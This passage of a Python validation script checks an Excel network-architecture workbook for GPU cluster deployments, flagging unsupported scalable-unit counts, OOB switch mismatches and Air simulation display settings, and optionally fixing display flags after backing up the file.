                                 f"(ADR-0150; missing or blank means No).")
        return
    if not enabled:
        return
    if not is_na:
        result.error("Settings", f"inference_only_enabled=Yes on '{arch}': only an ERA-00017 NA arch "
                                 f"(B = NA, e.g. 2-4-1-NA) is inference-only (ADR-0150).")
    ew = sorted(n.get('name') or n.get('function') for n in (parsed_nodes or [])
                if canonical_category(str(n.get('function') or ''), n.get('name')) in _EW_SWITCH_ROLES)
    if ew:
        result.error("Nodes", f"inference_only_enabled=Yes but E/W switch(es) present: {', '.join(ew)}.")
    gpu_profiles = set()
    if wb is not None and 'Wire Map' in getattr(wb, 'sheetnames', []):
        ws = wb['Wire Map']
        try:
            col_map = build_wiremap_column_map(ws)
        except ValueError:
            col_map = None  # malformed header already reported elsewhere
        if col_map:
            for row in ws.iter_rows(min_row=2, values_only=True):
                profile = _wm_cell(row, col_map, 'network_profile')
                if _classify_node_profile(profile) == 'gpu':
                    gpu_profiles.add(profile)
    if gpu_profiles:
        result.error("Wire Map", f"inference_only_enabled=Yes but GPU NIC row(s) present, profile(s): "
                                 f"{', '.join(sorted(gpu_profiles))}.")
    gpu_vlans = sorted(str(v.get('id')) for v in (parsed_vlans or [])
                       if 'gpu' in str(v.get('name') or '').lower()  # excel_parser subnet_map 'gpu' alias
                       or str(v.get('vrf') or '').strip().upper() == 'GPU')
    if gpu_vlans:
        result.error("VLANs & Profiles", f"inference_only_enabled=Yes but GPU VLAN(s) present: {', '.join(gpu_vlans)}.")


def validate_single_tier_su(settings, parsed_nodes, result):
    """Flag deployments outside the generator-supported architecture model.

    The legacy scale-sample path still uses ``arch_scaling.py``. For the
    source-derived XLSX generator, the authoritative support matrix is
    ``scripts/models/<arch>.yaml`` because it can include source rows that
    are documented but intentionally skipped until templates exist.
    """
    try:
        from arch_scaling import expected_oob_switches, node_name_to_su
    except ImportError:
        return  # tooling not available in this environment
    if not settings:
        return
    arch = str(settings.get('architecture', '')).strip()
    if not arch:
        return

    supported_sus = None
    model_row = None
    nodes_per_su = 4
    try:
        from models import ModelError, available_sus, get_arch_row, load_arch_model
    except ImportError:
        ModelError = None
    else:
        try:
            model = load_arch_model(arch)
            nodes_per_su = int(model.get('nodes_per_su') or nodes_per_su)
        except ModelError:
            pass
        try:
            supported_sus = available_sus(arch)
        except ModelError:
            supported_sus = None

    # Count distinct active SU indices from Nodes tab. The source-derived
    # models decide how many gpu-NN rows belong to one SU; GB300 B300 uses
    # four, while GB300 NVL72 uses eighteen.
    active_sus = set()
    for n in parsed_nodes:
        if not n.get('enabled', True):
            continue
        su = _node_name_to_su_for_model(n.get('name', ''), nodes_per_su, node_name_to_su)
        if su is not None:
            active_sus.add(su)
    if not active_sus:
        return

    su_count = max(active_sus)  # the highest SU index in active rows
    if supported_sus is None:
        # Public distribution: the generator models are absent. The per-SU
        # snapshot in arch_scaling is the same discrete set (a drift test pins
        # it to the models), so unsupported counts between supported ones --
        # 2-8-9-400 at SU 5 -- are refused here too.
        from arch_scaling import supported_su_counts
        supported_sus = supported_su_counts(arch)
        if not supported_sus:
            return  # unknown arch — skip silently
    if supported_sus:
        if su_count not in supported_sus:
            supported = ", ".join(str(su) for su in supported_sus)
            result.error(
                "Nodes",
                f"Active SU count ({su_count}) is not generator-supported "
                f"for {arch}. Supported generator SUs: {supported}. "
                f"Source rows that need missing roles/templates must stay "
                f"documented in the model but skipped by generation.")
            return
        if ModelError is not None:
            try:
                _, model_row = get_arch_row(arch, su_count)
            except ModelError:
                model_row = None

    # Warn (not error) if OOB switch count doesn't match the source model.
    # Use canonical_category so hostname-classified oob-switches (where
    # Function column is blank but name starts oob-switch-) are counted too.
    oob_in_nodes = sum(
        1 for n in parsed_nodes
        if n.get('enabled', True)
        and canonical_category(str(n.get('function', '')),
                               str(n.get('name', ''))) == 'oob-switch'
    )
    expected_oob = None
    notes = None
    if model_row:
        expected_oob = int(model_row.get("oob", 0) or 0)
        notes = "source-derived architecture model"
    else:
        # Fallback (public tree, or a model row the source model lacks):
        # single-tier table, else the per-SU snapshot that also covers
        # multi-tier scales and multi-tier-only arches such as 2-4-5-800.
        # Neither having data is reported, not skipped (ADR-0076 D4).
        expected = expected_oob_switches(arch, su_count)
        if expected is None:
            result.warn(
                "Nodes",
                f"No OOB fan-out data for {arch} at SU={su_count}; the OOB "
                f"switch-count check was skipped. Compare {oob_in_nodes} "
                f"active OOB switch(es) against the architecture document "
                f"by hand.")
            return
        expected_oob, notes = expected

    # Zero active OOB switches is the worst undercount, not a reason to skip.
    if expected_oob and oob_in_nodes != expected_oob:
        result.warn(
            "Nodes",
            f"Active OOB switch count ({oob_in_nodes}) doesn't match "
            f"the expected {expected_oob} for {arch} at SU={su_count} "
            f"({notes}). Add or remove OOB switches to match the "
            f"architecture's fan-out table.")


def validate_air_oob_single_cable(ws, parsed_nodes, result, settings=None):
    """Each active node should have exactly ONE Display=Yes OOB row.

    Air's plain-Ubuntu nodes can't bond two OOB links — they'd either
    drop one silently or loop the bridge. Reflect that by enforcing
    1 Display=Yes OOB row per node.

    AIR-ONLY, and gated on `deploy_in_air`. The column this reads,
    `Display in Air`, feeds nothing but the Air topology — every consumer of
    `display_in_air` lives in `utils.py` / `topology_generator.py`, none in the
    switch configs or the Ansible inventory. On a physical deployment two OOB
    NICs per node are ordinary cabling (a host management port plus a separate
    BMC/LOM), so warning about them is noise aimed at a simulation the operator
    is not building.

    Absent `deploy_in_air` defaults to Yes, matching `excel_parser._…` at
    excel_parser.py:5324, so a workbook predating the key keeps today's
    behaviour and only an explicit `No` silences the check. (Note the sibling
    read at line ~920 defaults the same key to False for the switch-mgmt-IP
    rule; that asymmetry is pre-existing and left alone here.)
    """
    if not parsed_nodes:
        return
    if settings is not None:
        raw = str(settings.get('deploy_in_air', 'Yes')).strip().lower()
        if raw not in ('yes', 'true', '1'):
            return
    # Resolve Wire Map column indices via the header-alias map so we don't
    # silently mis-read if a future Excel reorders columns (every other
    # Wire Map validator in this file uses build_wiremap_column_map).
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return
    DISP_COL = col_map.get('display_in_air')
    SYSNAME_COL = col_map.get('system_name')
    SW_COL = col_map.get('switch_name')
    if not all((DISP_COL, SYSNAME_COL, SW_COL)):
        return
    # Build set of active *server* node names. Switch uplinks to the OOB
    # fabric are bonded by Cumulus (not Ubuntu) so the single-cable rule
    # doesn't apply — exclude any node whose function/role is a switch.
    active_names = set()
    for n in parsed_nodes:
        if not n.get('enabled', True):
            continue
        category = canonical_category(
            str(n.get('function', '')), str(n.get('name', '')))
        if category in _SWITCH_CATEGORIES:
            continue
        active_names.add(str(n.get('name', '')).strip())
    # Count Display=Yes OOB rows per node
    per_node_yes = {}
    for r in range(2, ws.max_row + 1):
        disp = ws.cell(r, DISP_COL).value
        sysname = ws.cell(r, SYSNAME_COL).value
        sw = ws.cell(r, SW_COL).value
        if not sw or 'oob-switch' not in str(sw):
            continue
        if str(disp).strip().lower() != 'yes':
            continue
        name_s = str(sysname or '').strip()
        if name_s not in active_names:
            continue
        per_node_yes.setdefault(name_s, []).append(r)
    for node, rows in per_node_yes.items():
        if len(rows) > 1:
            result.warn(
                "Wire Map",
                f"Node '{node}' has {len(rows)} Display=Yes OOB rows "
                f"(rows {rows}). Air's plain Ubuntu can't bond OOB links, so "
                f"leave ONE row Display=Yes — the host's OOB management port — "
                f"and set Display=No on the rest, including any BMC/LOM/iLO "
                f"row. This affects the Air topology only; the cabling itself "
                f"is unchanged. Set deploy_in_air=No if you are not building "
                f"a simulation.")


_SU_NAME_RE = re.compile(r'^(su-?\d+)', re.IGNORECASE)


def _su_of(node_name):
    m = _SU_NAME_RE.match(node_name)
    return m.group(1).lower() if m else node_name


def validate_su_dataplane_display_in_air(ws, parsed_nodes, result, settings=None):
    """Warn per SU when every GPU/CPU link of its compute nodes is Display=No.

    An SU whose nodes are cabled to the GPU rails and the CPU/in-band leaves
    but has all of those rows marked `Display in Air = No` builds an Air sim
    where the compute nodes have OOB only -- the data-plane the sim exists to
    exercise is silently absent. One or two No rows is a legitimate trim;
    *all* of them is almost always a copy-paste slip, so warn and let the
    operator flip them (see `apply_air_display_fix`).

    AIR-ONLY and gated on `deploy_in_air` exactly like the OOB single-cable
    rule above. Rows are classified with `classify_net_profile`; only `gpu`
    and `cpu` rows count. Nodes are grouped by the `su-NN` prefix of their
    name; a node without one is its own group.
    """
    if not parsed_nodes:
        return
    if settings is not None:
        raw = str(settings.get('deploy_in_air', 'Yes')).strip().lower()
        if raw not in ('yes', 'true', '1'):
            return
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return
    DISP_COL = col_map.get('display_in_air')
    SYSNAME_COL = col_map.get('system_name')
    PORT_COL = col_map.get('nic_port')
    PROFILE_COL = col_map.get('network_profile')
    if not all((DISP_COL, SYSNAME_COL, PORT_COL, PROFILE_COL)):
        return
    gpu_nodes = set()
    for n in parsed_nodes:
        if not n.get('enabled', True):
            continue
        if canonical_category(str(n.get('function', '')), str(n.get('name', ''))) == 'gpu':
            gpu_nodes.add(str(n.get('name', '')).strip())
    if not gpu_nodes:
        return
    # su -> {'nodes': set, 'rows': [(name, port)], 'yes': int, 'kinds': set}
    per_su = {}
    for r in range(2, ws.max_row + 1):
        name = str(ws.cell(r, SYSNAME_COL).value or '').strip()
        if name not in gpu_nodes:
            continue
        kind = classify_net_profile(str(ws.cell(r, PROFILE_COL).value or ''))
        if kind not in ('gpu', 'cpu'):
            continue
        su = per_su.setdefault(_su_of(name), {'nodes': set(), 'rows': [], 'yes': 0, 'kinds': set()})
        su['nodes'].add(name)
        su['kinds'].add(kind)
        port = str(ws.cell(r, PORT_COL).value or '').strip()
        if str(ws.cell(r, DISP_COL).value or '').strip().lower() == 'yes':
            su['yes'] += 1
        else:
            su['rows'].append((name, port))
    for su_name in sorted(per_su):
        su = per_su[su_name]
        if su['yes'] or not su['rows']:
            continue
        result.air_display_fix_rows.extend(su['rows'])
        kinds = '+'.join(sorted(su['kinds'], reverse=True))
        result.warn(
            "Wire Map",
            f"SU '{su_name}': all {len(su['rows'])} {kinds} links across "
            f"{len(su['nodes'])} compute node(s) are Display in Air = No. The Air "
            f"sim will build these nodes with OOB only and no data-plane links. "
            f"If that is unintended, set Display in Air = Yes on those rows "
            f"(re-run `make validate-excel` / `make generate` interactively to "
            f"apply the fix, or AIR_DISPLAY_FIX=yes). Set deploy_in_air=No if "
            f"you are not building a simulation.")


def apply_air_display_fix(xlsx_path, rows):
    """Set `Display in Air = Yes` on the given (system name, port) Wiremap rows.

    Backs the workbook up to archive/<date>/ first, then rewrites the intake
    `Wiremap` sheet in place. Rows are matched by (System Name (A), Port (A)),
    never by index, so the fix survives any reordering between validate and
    write. Returns the number of cells changed.
    """
    import intake_to_legacy

    xlsx_path = Path(xlsx_path).resolve()
    project_root = Path(__file__).resolve().parent.parent
    stamp = datetime.now()
    backup_dir = project_root / "archive" / stamp.strftime("%Y-%m-%d")
    backup_dir.mkdir(parents=True, exist_ok=True)
    backup = backup_dir / f"{xlsx_path.name}.{stamp.strftime('%H%M%S')}.bak"
    shutil.copy2(xlsx_path, backup)
    print(f"  Backed up workbook to {backup}")

    wb = openpyxl.load_workbook(xlsx_path)
    ws = wb["Wiremap"]
    cols = intake_to_legacy.column_map(ws)
    name_c, port_c, disp_c = cols.get("system name (a)"), cols.get("port (a)"), cols.get("display in air")
    if not all((name_c, port_c, disp_c)):
        raise ValueError("Wiremap sheet is missing System Name (A) / Port (A) / Display in Air")
    wanted = {(n, canonical_swp_port(p)) for n, p in rows}
    changed = 0
    for r in range(intake_to_legacy.header_row(ws) + 1, ws.max_row + 1):
        key = (str(ws.cell(r, name_c).value or '').strip(),
               canonical_swp_port(str(ws.cell(r, port_c).value or '').strip()))
        if key in wanted and str(ws.cell(r, disp_c).value or '').strip().lower() != 'yes':
            ws.cell(r, disp_c).value = "Yes"
            changed += 1
    wb.save(xlsx_path)
    return changed


def decide_air_display_fix(n_rows, env=None, stdin=None):
    """'yes' / 'no' for the override, from AIR_DISPLAY_FIX or an interactive prompt.

    AIR_DISPLAY_FIX=yes|no (any case) decides without prompting. Otherwise
    prompt only when stdin is a TTY; a non-interactive run (CI, redirected
    stdin) leaves the workbook alone and keeps the warning.
    """
    env = os.environ if env is None else env
    stdin = sys.stdin if stdin is None else stdin
    pref = str(env.get('AIR_DISPLAY_FIX', '')).strip().lower()
    if pref in ('yes', 'y', 'true', '1'):
        return 'yes'
    if pref in ('no', 'n', 'false', '0'):
        return 'no'
    if pref:
        print(f"  ⚠️  AIR_DISPLAY_FIX={pref!r} not understood — expected yes or no; not changing the workbook.")
        return 'no'
    if stdin is None or not hasattr(stdin, 'isatty') or not stdin.isatty():
        return 'no'
    try:
        answer = input(f"\n  Set Display in Air = Yes on these {n_rows} GPU/CPU rows? [y/N] ")
    except EOFError:
        return 'no'
    return 'yes' if answer.strip().lower() in ('y', 'yes') else 'no'


def main():
    parser = argparse.ArgumentParser(
        description="Validate an ERA Excel configuration file.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument('excel', metavar='EXCEL', help="Path to the Excel file to validate")
    args = parser.parse_args()

    result = validate_excel(args.excel)
    print(result.summary())

    if result.air_display_fix_rows:
        if decide_air_display_fix(len(result.air_display_fix_rows)) == 'yes':
            changed = apply_air_display_fix(args.excel, result.air_display_fix_rows)
            print(f"  ✓ Set Display in Air = Yes on {changed} row(s); re-validating...\n")
            result = validate_excel(args.excel)
            print(result.summary())
        else:
            print("  Leaving Display in Air as-is (override declined / non-interactive).")

    return 0 if result.ok else 1


if __name__ == '__main__':
    sys.exit(main())
